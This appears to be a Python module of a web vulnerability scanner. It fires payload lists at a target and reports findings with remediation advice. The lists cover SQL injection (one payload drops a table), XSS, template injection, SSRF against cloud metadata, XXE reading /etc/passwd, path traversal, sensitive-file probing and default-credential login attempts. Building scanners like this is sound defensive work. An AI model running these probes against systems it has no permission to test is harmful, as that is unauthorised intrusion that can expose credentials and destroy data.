from __future__ import annotations
import asyncio
import re
import time
from urllib.parse import urljoin, urlparse, urlencode, parse_qs, urlunparse

import httpx

from argus.core.models import ArgusConfig, Finding, ScanResult, Severity

SQLI_ERROR_BASED = [
    "'", '"', "' OR '1'='1", "' OR 1=1--", "\" OR \"1\"=\"1",
    "1; DROP TABLE users--", "' UNION SELECT NULL--",
    "admin'--", "' OR SLEEP(3)--", "1' AND SLEEP(3)--",
    "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
    "' OR 1=1 LIMIT 1--", "') OR ('1'='1", "1 UNION SELECT @@version--",
]

SQLI_BLIND_PAYLOADS = [
    ("' AND 1=1--",  "' AND 1=2--"),
    ("1 AND 1=1",    "1 AND 1=2"),
    ("' AND 'x'='x", "' AND 'x'='y"),
]

SQLI_ERRORS = [
    "sql syntax", "mysql_fetch", "ora-0", "postgresql", "sqlite",
    "syntax error", "unclosed quotation", "you have an error in your sql",
    "warning: mysql", "odbc sql", "db2 sql", "sql server",
    "microsoft ole db", "jdbc", "sqlexception",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    '"><script>alert(1)</script>',
    "<img src=x onerror=alert(1)>",
    "javascript:alert(1)",
    "<svg onload=alert(1)>",
    "';alert(1)//",
    "<iframe src=javascript:alert(1)>",
    "<body onload=alert(1)>",
    "{{7*7}}",
    "${7*7}",
    "#{7*7}",
]

SSTI_PAYLOADS = [
    ("{{7*7}}", "49"),
    ("${7*7}", "49"),
    ("#{7*7}", "49"),
    ("<%= 7*7 %>", "49"),
    ("{{config}}", "SECRET"),
    ("{{''.__class__.__mro__}}", "object"),
]

SSRF_PAYLOADS = [
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/user-data/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://100.100.100.200/latest/meta-data/",
    "http://localhost:22",
    "http://localhost:6379",
    "http://127.0.0.1:8080",
    "file:///etc/passwd",
    "dict://localhost:6379/info",
]

XXE_PAYLOADS = [
    '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><test>&xxe;</test>',
    '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY file SYSTEM "file:///etc/hostname">]><data>&file;</data>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>',
]

OPEN_REDIRECT_PAYLOADS = [
    "https://evil.com", "//evil.com", "/\\evil.com",
    "javascript:alert(1)", "data:text/html,<script>alert(1)</script>",
]

TRAVERSAL_PAYLOADS = [
    "../../../../etc/passwd",
    "..%2F..%2F..%2Fetc%2Fpasswd",
    "....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%252f..%252fetc%252fpasswd",
]

SENSITIVE_PATHS = [
    "/.env", "/.env.local", "/.env.production", "/.env.backup",
    "/.git/config", "/.git/HEAD", "/.git/COMMIT_EDITMSG",
    "/backup.zip", "/backup.tar.gz", "/dump.sql", "/database.sql",
    "/admin", "/admin/", "/administrator", "/wp-admin",
    "/phpinfo.php", "/info.php", "/test.php", "/debug.php",
    "/robots.txt", "/sitemap.xml", "/crossdomain.xml",
    "/.well-known/security.txt", "/.htaccess", "/.htpasswd",
    "/api/swagger.json", "/api/docs", "/swagger-ui.html",
    "/actuator", "/actuator/env", "/actuator/health",
    "/api/v1/users", "/api/v1/admin",
    "/server-status", "/server-info",
    "/config.php", "/config.yml", "/config.yaml", "/config.json",
    "/web.config", "/app.config",
    "/.DS_Store", "/Thumbs.db",
    "/graphql", "/graphiql", "/__graphql",
]

SECURITY_HEADERS = {
    "Strict-Transport-Security":      (Severity.HIGH,   "HSTS missing — HTTPS downgrade possible",          "Add: Strict-Transport-Security: max-age=31536000; includeSubDomains", "CWE-319", "OWASP A02"),
    "Content-Security-Policy":        (Severity.MEDIUM, "CSP missing — XSS risk significantly increased",   "Define strict CSP: Content-Security-Policy: default-src 'self'", "CWE-116", "OWASP A05"),
    "X-Frame-Options":                (Severity.MEDIUM, "Clickjacking protection missing",                  "Add: X-Frame-Options: DENY", "CWE-1021", "OWASP A05"),
    "X-Content-Type-Options":         (Severity.LOW,    "MIME sniffing protection missing",                 "Add: X-Content-Type-Options: nosniff", "CWE-430", "OWASP A05"),
    "Referrer-Policy":                (Severity.LOW,    "Referrer-Policy not set — data leakage risk",      "Add: Referrer-Policy: strict-origin-when-cross-origin", "CWE-200", "OWASP A05"),
    "Permissions-Policy":             (Severity.LOW,    "Permissions-Policy not set",                       "Add: Permissions-Policy: geolocation=(), microphone=(), camera=()", "CWE-284", "OWASP A05"),
    "Cross-Origin-Opener-Policy":     (Severity.LOW,    "COOP not set — cross-origin isolation missing",    "Add: Cross-Origin-Opener-Policy: same-origin", "CWE-346", "OWASP A05"),
    "Cross-Origin-Resource-Policy":   (Severity.LOW,    "CORP not set",                                     "Add: Cross-Origin-Resource-Policy: same-origin", "CWE-346", "OWASP A05"),
}

DANGEROUS_HEADERS = {
    "Server":        "Server version disclosure — reveals technology stack",
    "X-Powered-By":  "Technology disclosure — reveals framework/language",
    "X-AspNet-Version": "ASP.NET version disclosed",
    "X-AspNetMvc-Version": "ASP.NET MVC version disclosed",
}

COMMON_CREDENTIALS = [
    ("admin", "admin"), ("admin", "password"), ("admin", "123456"),
    ("root",  "root"),  ("root", "toor"), ("test", "test"),
    ("guest", "guest"), ("admin", ""), ("administrator", "administrator"),
]

AUTH_ENDPOINTS = [
    "/login", "/admin/login", "/wp-login.php", "/auth/login",
    "/api/login", "/api/auth", "/signin", "/user/login",
]

CORS_ORIGINS = [
    "https://evil.com",
    "https://evil.example.com",
    "null",
    "https://attacker.com",
]

CVSS = {
    Severity.CRITICAL: "9.0-10.0",
    Severity.HIGH:     "7.0-8.9",
    Severity.MEDIUM:   "4.0-6.9",
    Severity.LOW:      "0.1-3.9",
    Severity.INFO:     "0.0",
}

async def _check_headers(url: str, client: httpx.AsyncClient) -> list[Finding]:
    findings = []
    try:
        r = await client.get(url, timeout=12)
        headers = {k.lower(): v for k, v in r.headers.items()}

        for header, (severity, msg, remediation, cwe, owasp) in SECURITY_HEADERS.items():
            if header.lower() not in headers:
                findings.append(Finding(
                    title=f"Missing security header: {header}",
                    severity=severity,
                    description=f"{msg}\nOWASP: {owasp} | CWE: {cwe} | CVSS: {CVSS[severity]}",
                    evidence=f"GET {url} — header '{header}' absent in response",
                    remediation=remediation,
                    module="web/headers",
                ))

        for header, msg in DANGEROUS_HEADERS.items():
            if header.lower() in headers:
                val = headers[header.lower()]
                findings.append(Finding(
                    title=f"Information disclosure: {header}",
                    severity=Severity.LOW,
                    description=f"{msg}\nValue: {val}\nOWASP: A05 | CWE: CWE-200",
                    evidence=f"{header}: {val}",
                    remediation=f"Remove or obscure the {header} response header",
                    module="web/headers",
                ))

        for cookie_header in r.headers.get_list("set-cookie") if hasattr(r.headers, "get_list") else [r.headers.get("set-cookie","")]:
            if cookie_header:
                if "httponly" not in cookie_header.lower():
                    findings.append(Finding(
                        title="Cookie missing HttpOnly flag",
                        severity=Severity.MEDIUM,
                        description="Cookie without HttpOnly is accessible via JavaScript — XSS can steal session.\nOWASP: A07 | CWE: CWE-1004",
                        evidence=f"Set-Cookie: {cookie_header[:100]}",
                        remediation="Add HttpOnly flag to all session cookies",
                        module="web/headers",
                    ))
                if "secure" not in cookie_header.lower() and url.startswith("https"):
                    findings.append(Finding(
                        title="Cookie missing Secure flag",
                        severity=Severity.MEDIUM,
                        description="Cookie without Secure flag may be transmitted over HTTP.\nOWASP: A02 | CWE: CWE-614",
                        evidence=f"Set-Cookie: {cookie_header[:100]}",
                        remediation="Add Secure flag to all cookies on HTTPS sites",
                        module="web/headers",
                    ))
                if "samesite" not in cookie_header.lower():
                    findings.append(Finding(
                        title="Cookie missing SameSite attribute",
                        severity=Severity.LOW,
                        description="Missing SameSite increases CSRF risk.\nOWASP: A07 | CWE: CWE-352",
                        evidence=f"Set-Cookie: {cookie_header[:100]}",
                        remediation="Add SameSite=Strict or SameSite=Lax to all cookies",
                        module="web/headers",
                    ))

        if str(r.url).startswith("http://"):
            findings.append(Finding(
                title="Plaintext HTTP — no TLS",
                severity=Severity.HIGH,
                description="All traffic transmitted unencrypted.\nOWASP: A02 | CWE: CWE-319 | CVSS: 7.5",
                remediation="Enable HTTPS and redirect all HTTP to HTTPS with 301",
                module="web/headers",
            ))

    except Exception as e:
        findings.append(Finding(
            title="Header check error",
            severity=Severity.INFO,
            description=str(e), module="web/headers",
        ))
    return findings

async def _check_cors(url: str, client: httpx.AsyncClient) -> list[Finding]:
    findings = []
    for origin in CORS_ORIGINS:
        try:
            r = await client.options(url, headers={"Origin": origin, "Access-Control-Request-Method": "GET"}, timeout=8)
            acao = r.headers.get("access-control-allow-origin", "")
            acac = r.headers.get("access-control-allow-credentials", "")

            if acao == origin or acao == "*":
                severity = Severity.HIGH if acac.lower() == "true" else Severity.MEDIUM
                findings.append(Finding(
                    title="Misconfigured CORS policy",
                    severity=severity,
                    description=f"Server reflects attacker-controlled origin '{origin}'.\n"
                                f"Access-Control-Allow-Credentials: {acac}\n"
                                f"OWASP: A04 | CWE: CWE-942 | CVSS: {CVSS[severity]}",
                    evidence=f"Origin: {origin}\nAccess-Control-Allow-Origin: {acao}\nAccess-Control-Allow-Credentials: {acac}",
                    remediation="Whitelist specific trusted origins. Never reflect arbitrary Origin headers. Never combine * with credentials.",
                    module="web/cors",
                ))
                break
        except Exception:
            continue
    return findings

async def _check_sensitive_paths(base_url: str, client: httpx.AsyncClient) -> list[Finding]:
    findings = []
    tasks = [client.get(urljoin(base_url, p), timeout=8) for p in SENSITIVE_PATHS]
    responses = await asyncio.gather(*tasks, return_exceptions=True)

    critical_paths = {"/.env", "/.git/config", "/backup.zip", "/dump.sql", "/database.sql"}
    high_paths     = {"/phpinfo.php", "/info.php", "/actuator/env", "/config.php", "/.htpasswd"}

    for path, resp in zip(SENSITIVE_PATHS, responses):
        if isinstance(resp, Exception): continue
        if resp.status_code == 200 and len(resp.content) > 10:
            if path in critical_paths:
                sev = Severity.CRITICAL
            elif path in high_paths:
                sev = Severity.HIGH
            else:
                sev = Severity.MEDIUM

            findings.append(Finding(
                title=f"Sensitive file exposed: {path}",
                severity=sev,
                description=f"File {path} is publicly accessible ({len(resp.content)} bytes).\n"
                            f"OWASP: A05 | CWE: CWE-538 | CVSS: {CVSS[sev]}",
                evidence=f"GET {urljoin(base_url, path)} → HTTP 200\nContent-Length: {len(resp.content)}",
                remediation=f"Remove {path} from web root or block via web server config / .htaccess",
                module="web/paths",
            ))
    return findings

async def _test_sqli(url: str, client: httpx.AsyncClient) -> list[Finding]:
    findings = []
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    if not params:
        return []

    for param in list(params.keys())[:5]:
        for payload in SQLI_ERROR_BASED:
            test_params = {k: v[0] for k, v in params.items()}
            test_params[param] = payload
            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
            try:
                r = await client.get(test_url, timeout=10)
                body = r.text.lower()
                for error in SQLI_ERRORS:
                    if error in body:
                        findings.append(Finding(
                            title=f"SQL Injection (Error-Based) — parameter: {param}",
                            severity=Severity.CRITICAL,
                            description=f"SQL error leaked with payload: {payload}\n"
                                        f"OWASP: A03 | CWE: CWE-89 | CVSS: 9.8",
                            evidence=f"URL: {test_url}\nSQL error in response: '{error}'",
                            remediation="Use parameterized queries / prepared statements. Never concatenate user input into SQL.",
                            module="web/sqli",
                        ))
                        return findings
            except Exception:
                continue

        for true_payload, false_payload in SQLI_BLIND_PAYLOADS:
            try:
                tp = {k: v[0] for k, v in params.items()}
                fp = {k: v[0] for k, v in params.items()}
                tp[param] = true_payload
                fp[param] = false_payload
                r_true  = await client.get(urlunparse(parsed._replace(query=urlencode(tp))), timeout=10)
                r_false = await client.get(urlunparse(parsed._replace(query=urlencode(fp))), timeout=10)
                if abs(len(r_true.text) - len(r_false.text)) > 50:
                    findings.append(Finding(
                        title=f"SQL Injection (Blind Boolean-Based) — parameter: {param}",
                        severity=Severity.CRITICAL,
                        description=f"Response differs by {abs(len(r_true.text)-len(r_false.text))} bytes between true/false payloads.\n"
                                    f"OWASP: A03 | CWE: CWE-89 | CVSS: 9.8",
                        evidence=f"True payload: {true_payload} → {len(r_true.text)} bytes\nFalse payload: {false_payload} → {len(r_false.text)} bytes",
                        remediation="Use parameterized queries / prepared statements.",
                        module="web/sqli",
                    ))
                    return findings
            except Exception:
                continue

    return findings

async def _test_xss(url: str, client: httpx.AsyncClient) -> list[Finding]:
    findings = []
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    if not params:
        return []

    for param in list(params.keys())[:4]:
        for payload in XSS_PAYLOADS[:8]:
            test_params = {k: v[0] for k, v in params.items()}
            test_params[param] = payload
            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
            try:
                r = await client.get(test_url, timeout=8)
                if payload in r.text:
                    if payload in ("{{7*7}}", "${7*7}", "#{7*7}") and "49" in r.text:
                        findings.append(Finding(
                            title=f"Server-Side Template Injection (SSTI) — parameter: {param}",
                            severity=Severity.CRITICAL,
                            description=f"Template expression evaluated server-side.\nOWASP: A03 | CWE: CWE-94 | CVSS: 9.8",
                            evidence=f"Payload: {payload}\nExpression evaluated in response",
                            remediation="Never pass user input to template engines. Use sandboxed rendering.",
                            module="web/ssti",
                        ))
                    else:
                        findings.append(Finding(
                            title=f"Reflected XSS — parameter: {param}",
                            severity=Severity.HIGH,
                            description=f"Payload reflected unescaped in response.\nOWASP: A03 | CWE: CWE-79 | CVSS: 7.4",
                            evidence=f"Payload: {payload}\nURL: {test_url}",
                            remediation="Encode all user input before HTML rendering. Implement strict CSP.",
                            module="web/xss",
                        ))
                    break
            except Exception:
                continue
    return findings

async def _test_csrf(url: str, client: httpx.AsyncClient) -> list[Finding]:
    findings = []
    try:
        r = await client.get(url, timeout=10)
        body = r.text.lower()
        has_form  = "<form" in body and ('method="post"' in body or "method='post'" in body)
        has_token = any(t in body for t in ["csrf", "_token", "authenticity_token", "nonce", "__requestverificationtoken"])

        if has_form and not has_token:
            findings.append(Finding(
                title="CSRF — Missing anti-CSRF token on POST form",
                severity=Severity.HIGH,
                description="POST forms detected without CSRF protection.\nOWASP: A07 | CWE: CWE-352 | CVSS: 8.0",
                evidence=f"GET {url} — POST form without CSRF token",
                remediation="Implement synchronizer token pattern or SameSite=Strict cookies on all state-changing forms.",
                module="web/csrf",
            ))
    except Exception:
        pass
    return findings

async def _test_ssrf(url: str, client: httpx.AsyncClient) -> list[Finding]:
    findings = []
    parsed = urlparse(url)
    params = parse_qs(parsed.query)

    ssrf_params = [p for p in params if any(k in p.lower() for k in
                   ["url", "uri", "link", "src", "source", "dest", "redirect",
                    "path", "feed", "host", "webhook", "callback", "proxy", "fetch"])]

    for param in ssrf_params:
        for payload in SSRF_PAYLOADS[:4]:
            test_params = {k: v[0] for k, v in params.items()}
            test_params[param] = payload
            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
            try:
                r = await client.get(test_url, timeout=6)
                if r.status_code in (200, 301, 302) and len(r.content) > 0:
                    if any(kw in r.text.lower() for kw in ["ami-id", "instance-id", "hostname", "root:", "metadata"]):
                        findings.append(Finding(
                            title=f"SSRF — Server-Side Request Forgery — parameter: {param}",
                            severity=Severity.CRITICAL,
                            description=f"Server fetched internal resource via parameter '{param}'.\nOWASP: A10 | CWE: CWE-918 | CVSS: 9.8",
                            evidence=f"Payload: {payload}\nResponse contains internal data",
                            remediation="Whitelist allowed URLs. Disable redirects. Use egress filtering. Never fetch user-supplied URLs.",
                            module="web/ssrf",
                        ))
                        break
            except Exception:
                continue
    return findings

async def _test_xxe(base_url: str, client: httpx.AsyncClient) -> list[Finding]:
    findings = []
    xml_endpoints = ["/api/upload", "/api/xml", "/upload", "/import", "/parse"]

    for endpoint in xml_endpoints:
        url = urljoin(base_url, endpoint)
        for payload in XXE_PAYLOADS[:2]:
            try:
                r = await client.post(url, content=payload,
                                      headers={"Content-Type": "application/xml"}, timeout=8)
                if r.status_code not in (404, 405) and any(
                    kw in r.text for kw in ["root:", "daemon:", "hostname", "ami-"]
                ):
                    findings.append(Finding(
                        title="XXE — XML External Entity Injection",
                        severity=Severity.CRITICAL,
                        description=f"XXE payload processed — internal file content returned.\nOWASP: A03 | CWE: CWE-611 | CVSS: 9.1",
                        evidence=f"POST {url}\nPayload: {payload[:80]}\nResponse: {r.text[:200]}",
                        remediation="Disable external entity processing in XML parser. Use JSON where possible.",
                        module="web/xxe",
                    ))
                    return findings
            except Exception:
                continue
    return findings

async def _test_open_redirect(url: str, client: httpx.AsyncClient) -> list[Finding]:
    findings = []
    parsed = urlparse(url)
    params = parse_qs(parsed.query)

    redirect_params = [p for p in params if any(k in p.lower() for k in
                       ["redirect", "return", "next", "url", "goto", "dest", "destination", "forward", "to"])]

    for param in redirect_params:
        for payload in OPEN_REDIRECT_PAYLOADS:
            test_params = {k: v[0] for k, v in params.items()}
            test_params[param] = payload
            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
            try:
                r = await client.get(test_url, timeout=8, follow_redirects=False)
                location = r.headers.get("location", "")
                if r.status_code in (301, 302, 303, 307, 308) and "evil.com" in location:
                    findings.append(Finding(
                        title=f"Open Redirect — parameter: {param}",
                        severity=Severity.MEDIUM,
                        description=f"Application redirects to attacker-controlled URL.\nOWASP: A01 | CWE: CWE-601 | CVSS: 6.1",
                        evidence=f"GET {test_url}\nLocation: {location}",
                        remediation="Validate redirect URLs against a whitelist. Use relative paths.",
                        module="web/redirect",
                    ))
                    break
            except Exception:
                continue
    return findings

async def _test_path_traversal(base_url: str, client: httpx.AsyncClient) -> list[Finding]:
    findings = []
    parsed = urlparse(base_url)
    params = parse_qs(parsed.query)

    file_params = [p for p in params if any(k in p.lower() for k in
                   ["file", "path", "page", "include", "doc", "template", "view", "load"])]

    for param in file_params:
        for payload in TRAVERSAL_PAYLOADS:
            test_params = {k: v[0] for k, v in params.items()}
            test_params[param] = payload
            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
            try:
                r = await client.get(test_url, timeout=8)
                if "root:" in r.text or "daemon:" in r.text or "[boot loader]" in r.text:
                    findings.append(Finding(
                        title=f"Path Traversal / LFI — parameter: {param}",
                        severity=Severity.CRITICAL,
                        description=f"File system traversal succeeded — system file content returned.\nOWASP: A01 | CWE: CWE-22 | CVSS: 9.3",
                        evidence=f"Payload: {payload}\nResponse contains /etc/passwd content",
                        remediation="Canonicalize paths and validate against allowed base directory. Never pass user input to file operations.",
                        module="web/traversal",
                    ))
                    return findings
            except Exception:
                continue
    return findings

async def _test_http_methods(url: str, client: httpx.AsyncClient) -> list[Finding]:
    findings = []
    try:
        r = await client.options(url, timeout=8)
        allow = r.headers.get("allow", "").upper()
        dangerous = [m for m in ["TRACE", "TRACK", "PUT", "DELETE", "PATCH"] if m in allow]
        if "TRACE" in dangerous or "TRACK" in dangerous:
            findings.append(Finding(
                title="Dangerous HTTP method enabled: TRACE/TRACK",
                severity=Severity.MEDIUM,
                description="TRACE/TRACK methods enabled — Cross-Site Tracing (XST) possible.\nOWASP: A05 | CWE: CWE-693",
                evidence=f"OPTIONS {url}\nAllow: {allow}",
                remediation="Disable TRACE and TRACK HTTP methods in web server configuration.",
                module="web/methods",
            ))
        if any(m in dangerous for m in ["PUT", "DELETE"]):
            findings.append(Finding(
                title=f"Potentially dangerous HTTP methods: {[m for m in dangerous if m in ['PUT','DELETE']]}",
                severity=Severity.LOW,
                description=f"Write methods enabled on web server.\nOWASP: A05 | CWE: CWE-650",
                evidence=f"OPTIONS {url}\nAllow: {allow}",
                remediation="Restrict HTTP methods to only GET and POST unless REST API requires otherwise.",
                module="web/methods",
            ))
    except Exception:
        pass
    return findings

async def _test_auth_bruteforce(base_url: str, client: httpx.AsyncClient) -> list[Finding]:
    findings = []
    for endpoint in AUTH_ENDPOINTS[:3]:
        url = urljoin(base_url, endpoint)
        try:
            times = []
            for user, pwd in COMMON_CREDENTIALS[:3]:
                start = time.monotonic()
                r = await client.post(url, data={"username":user,"password":pwd}, timeout=8)
                elapsed = time.monotonic() - start
                times.append((r.status_code, elapsed))

            statuses = [t[0] for t in times]
            if all(s in (200, 302) for s in statuses):
                findings.append(Finding(
                    title=f"Possible default credentials accepted — {endpoint}",
                    severity=Severity.CRITICAL,
                    description=f"Login endpoint returned success for common credentials.\nOWASP: A07 | CWE: CWE-521 | CVSS: 9.8",
                    evidence=f"POST {url} with admin/admin → HTTP {statuses[0]}",
                    remediation="Change default credentials immediately. Implement account lockout after 5 failed attempts.",
                    module="web/auth",
                ))
            elif len(set(statuses)) == 1 and statuses[0] not in (404, 429):
                avg_time = sum(t[1] for t in times) / len(times)
                if avg_time < 0.5:
                    findings.append(Finding(
                        title=f"No rate limiting on login endpoint — {endpoint}",
                        severity=Severity.HIGH,
                        description=f"Login endpoint has no rate limiting — brute force attack possible.\nOWASP: A07 | CWE: CWE-307 | CVSS: 7.5",
                        evidence=f"3 rapid POST requests to {url} — no 429 or lockout response",
                        remediation="Implement rate limiting (max 5 attempts / 15 min), CAPTCHA, and account lockout.",
                        module="web/auth",
                    ))
        except Exception:
            continue
    return findings

async def run(config: ArgusConfig, result: ScanResult) -> ScanResult:
    target = result.target
    if not target.startswith("http"):
        target = f"https://{target}"

    async with httpx.AsyncClient(follow_redirects=True, verify=False) as client:
        (
            headers_f, cors_f, paths_f, sqli_f, xss_f,
            csrf_f, ssrf_f, xxe_f, redirect_f, traversal_f,
            methods_f, auth_f,
        ) = await asyncio.gather(
            _check_headers(target, client),
            _check_cors(target, client),
            _check_sensitive_paths(target, client),
            _test_sqli(target, client),
            _test_xss(target, client),
            _test_csrf(target, client),
            _test_ssrf(target, client),
            _test_xxe(target, client),
            _test_open_redirect(target, client),
            _test_path_traversal(target, client),
            _test_http_methods(target, client),
            _test_auth_bruteforce(target, client),
        )

    for f in [
        *headers_f, *cors_f, *paths_f, *sqli_f, *xss_f,
        *csrf_f, *ssrf_f, *xxe_f, *redirect_f, *traversal_f,
        *methods_f, *auth_f,
    ]:
        result.add_finding(f)

    return result
